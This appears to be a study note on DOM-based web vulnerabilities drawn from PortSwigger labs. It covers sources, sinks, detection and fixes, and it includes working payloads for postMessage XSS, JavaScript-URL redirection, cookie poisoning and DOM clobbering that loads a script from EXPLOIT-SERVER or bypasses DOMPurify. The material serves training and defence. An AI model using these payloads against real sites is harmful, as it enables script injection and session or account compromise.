# DOM-based vulnerabilities

[Back to index](../README.md) | Source: PortSwigger Web Security Academy, *DOM-based vulnerabilities*

Placeholders: `TARGET` is the vulnerable site and `EXPLOIT-SERVER` is a server you control. DOM XSS with URL data is in the [XSS note](xss.md).

## Description

JavaScript on the page takes a value controlled by the attacker (**source**) and passes it to a dangerous function (**sink**) without checking it. All of it may happen in the browser, so the server sometimes never sees the payload.

**Common sources**

| Type | Examples |
| --- | --- |
| URL | `location`, `document.URL`, `document.documentURI`, `document.baseURI` |
| Navigation | `document.referrer`, `window.name`, `history.state` |
| Storage | `document.cookie`, `localStorage`, `sessionStorage`, IndexedDB |
| Messages | `postMessage` |
| From the server | Reflected or stored data that a script processes |

**Sinks and what they allow**

| Vulnerability | Typical sinks | Impact |
| --- | --- | --- |
| DOM XSS | `innerHTML`, `document.write()` | Run JavaScript |
| JavaScript injection | `eval()`, `Function()`, `setTimeout()` | Run JavaScript |
| Open redirection | `location`, `location.assign()`, `open()` | Phishing, or XSS with `javascript:` |
| Cookie manipulation | `document.cookie` | Session fixation, or XSS if the cookie is reflected |
| Link manipulation | `element.href`, `src`, `action` | Send forms to another server |
| DOM data manipulation | `script.src`, `setAttribute()` | From visual changes to running code |
| Domain manipulation | `document.domain` | Break the same-origin policy |
| WebSocket URL poisoning | `WebSocket()` | Capture or falsify messages |
| Ajax header manipulation | `setRequestHeader()` | Depends on the header |
| Web message manipulation | `postMessage()` | Attack the receiving page |
| Local storage manipulation | `localStorage.setItem()` | Useful if the value is later read unsafely |
| Client-side SQL, XPath or JSON injection | `executeSql()`, `document.evaluate()`, `JSON.parse()` | Change data or logic |
| Local file path | `FileReader.readAsText()` | Read local files |
| Denial of service | `RegExp()`, `requestFileSystem()` | Block the browser |

**DOM clobbering** is different: you inject harmless-looking HTML whose `id` or `name` replaces a JavaScript variable.

## How to detect it

1. Use **DOM Invader** in Burp's browser. It lists sources, sinks and messages, and tests clobbering.
2. Manually, search all scripts (`Ctrl+Shift+F`):

| Search | What for |
| --- | --- |
| `addEventListener('message'` | Web messages |
| `location =`, `location.href`, `location.hash` | Redirections |
| `document.cookie =` | Cookies |
| `window.x \|\| {}` | DOM clobbering |
| `innerHTML`, `eval(`, `setTimeout(` | Execution |

3. Set a breakpoint and follow the value from the source to the sink.
4. For messages, check whether `e.origin` is validated, and how.

## How to fix or prevent it

1. Do not pass untrusted data to a sink. If it is unavoidable, use an **allowlist**.
2. Encode for the correct context, and use `textContent` instead of `innerHTML`.
3. In messages, compare `e.origin` with `===`. Do not use `indexOf`, `startsWith` or `endsWith`. When sending, give the exact destination instead of `*`.
4. In redirections, use an identifier or accept only internal paths.
5. Against clobbering: avoid `window.x || {}`, check types (`attributes instanceof NamedNodeMap`) and use an updated DOMPurify.

Vulnerable:

```javascript
window.addEventListener('message', e => {
  if (e.origin.indexOf('example.com') > -1) box.innerHTML = e.data;
});
```

Fixed:

```javascript
window.addEventListener('message', e => {
  if (e.origin !== 'https://app.example.com') return;
  box.textContent = String(e.data);
});
```

## Techniques and payloads

### 1. Web message without origin validation

**When:** a `message` listener passes the data to a sink, and the page can be framed.

```html
<iframe src="https://TARGET/" onload="this.contentWindow.postMessage('<img src=1 onerror=print()>','*')"></iframe>
```

Lab: DOM XSS using web messages (Practitioner)

### 2. Web message towards `location`

**When:** the listener redirects to the received value and only checks that it contains `http:` or `https:`.

Put the text it looks for in a comment:

```html
<iframe src="https://TARGET/" onload="this.contentWindow.postMessage('javascript:print()//http:','*')"></iframe>
```

Lab: DOM XSS using web messages and a JavaScript URL (Practitioner)

### 3. Web message in JSON

**When:** the listener uses `JSON.parse()` and acts according to a field such as `type`.

**Identify:** read each `case` of the `switch` and look for one that reaches a sink (`iframe.src`, `location`, `innerHTML`).

```html
<iframe src="https://TARGET/" onload='this.contentWindow.postMessage("{\"type\":\"load-channel\",\"url\":\"javascript:print()\"}","*")'></iframe>
```

Lab: DOM XSS using web messages and JSON.parse (Practitioner)

### 4. Avoid a weak origin check

**When:** the listener checks `e.origin` with text functions. In the theory, without a dedicated lab.

| Check | Origin that passes |
| --- | --- |
| `indexOf('example.com') > -1` | `http://example.com.evil.net` |
| `startsWith('https://example.com')` | `https://example.com.evil.net` |
| `endsWith('example.com')` | `http://evilexample.com` |

### 5. Open redirection

**When:** a script takes the destination from the URL.

**Identify:** the "Back" link or similar uses `location` with a regular expression.

```text
https://TARGET/article?articleId=4&url=https://EXPLOIT-SERVER/
```

If you control the **start** of the value, try `javascript:alert(1)`: it becomes XSS.

Lab: DOM-based open redirection (Practitioner)

### 6. Cookie manipulation

**When:** a script saves the URL or a parameter in a cookie, and another page writes it unsafely.

**Identify:** look for cookies such as "last product viewed" and see where they are reflected.

Two steps in one iframe: first poison the cookie, then load the page that uses it.

```html
<iframe src="https://TARGET/item?itemId=1&'><script>print()</script>"
  onload="if(!window.x)this.src='https://TARGET';window.x=1;"></iframe>
```

Lab: DOM-based cookie manipulation (Practitioner)

### 7. DOM clobbering: replace a variable

**When:** you can write HTML with `id` and `name`, but not scripts, and the code uses a global variable with a default value:

```javascript
let config = window.config || { url: '/default.js' };
```

Two links with the same `id` form a collection, and `name` creates the property:

```html
<a id=config><a id=config name=url href=//EXPLOIT-SERVER/evil.js>
```

If the value ends in an HTML attribute, `cid:` keeps the quotes unencoded and DOMPurify allowed it:

```html
<a id=defaultConfig><a id=defaultConfig name=image href="cid:&quot;onerror=alert(1)//">
```

The variable is replaced when the page loads **again**, so another action may be needed.

Lab: Exploiting DOM clobbering to enable XSS (Expert)

### 8. DOM clobbering: confuse a filter

**When:** the filter goes through `element.attributes` to remove events. A field called `attributes` hides that property, so nothing is removed.

```html
<form id=x tabindex=0 onfocus=print()><input id=attributes>
```

Focus it from another page with the hash, waiting until the comment loads:

```html
<iframe src="https://TARGET/article?articleId=3" onload="setTimeout(()=>this.src=this.src+'#x',500)"></iframe>
```

Lab: Clobbering DOM attributes to bypass HTML filters (Expert)

## Beyond the Academy

Additions that do not come from the Academy.

### See the messages of a page

Paste this in the console before using the application:

```javascript
window.addEventListener('message', e => console.log(e.origin, e.data), true);
```

To find the listeners: DevTools > Sources > "Global Listeners", or `getEventListeners(window)` in the console.

### Send messages without an iframe

If the page forbids frames, use a window. It needs a click from the victim:

```html
<button onclick="w=open('https://TARGET/');setTimeout(()=>w.postMessage('PAYLOAD','*'),3000)">Go</button>
```

### `null` origins

An iframe with `sandbox` has `null` as its origin. Checks such as `e.origin === window.origin` may pass if both are `null`.

### Data leaked by messages

Check the opposite direction too: a page that sends tokens with `postMessage(data, '*')` gives them to whoever frames or opens it. It is common in OAuth pop-ups.

### More clobbering patterns

```html
<form id=x><input name=y value=1></form>     <!-- x.y.value -->
<iframe name=x srcdoc="<a id=y href=//e.com></a>"></iframe>   <!-- x.y -->
<img name=currentScript>                       <!-- document.currentScript -->
```

### Avoiding false positives

- Static analysis reports many flows that cannot be reached. Prove it in the browser.
- An open redirection alone is often low severity. Look for a chain: OAuth, SSRF or `javascript:`.
- Modern browsers encode `location.search` and `location.hash`, so the payload may arrive encoded and not work.
- Chrome disables the `document.domain` setter by default, and `executeSql()` no longer exists in current browsers.

## Review questions

Self-check questions on the causes, limits and defences of this topic. Click one to see its answer.

<details>
<summary>Why can a DOM-based payload be invisible to the server and the WAF?</summary>

The browser does not send the part of the URL after `#`. If the source is the fragment, `window.name` or a web message, the payload never leaves the browser, and server logs show a normal request.

</details>

<details>
<summary>What makes an <code>event.origin</code> check unsafe?</summary>

Partial comparison. `indexOf('example.com')` accepts `example.com.evil.net`, and `endsWith('example.com')` accepts `evilexample.com`. The check must compare the complete origin. The data must also be handled as untrusted, because an XSS on the trusted origin can send messages.

</details>

<details>
<summary>How can HTML without scripts change the behaviour of JavaScript?</summary>

Through DOM clobbering. Elements with `id` or `name` create properties in `window` or `document`, so an injected link can take the place of an undefined variable such as `window.config`. It matters because sanitizers may allow those attributes.

</details>

<details>
<summary>What do Trusted Types solve, and what is left out?</summary>

They make sinks such as `innerHTML` reject plain strings, so the review is reduced to the policies that create trusted values. They do not cover every sink, such as navigation to a normal URL, and a policy that returns its input unchanged gives no protection.

</details>
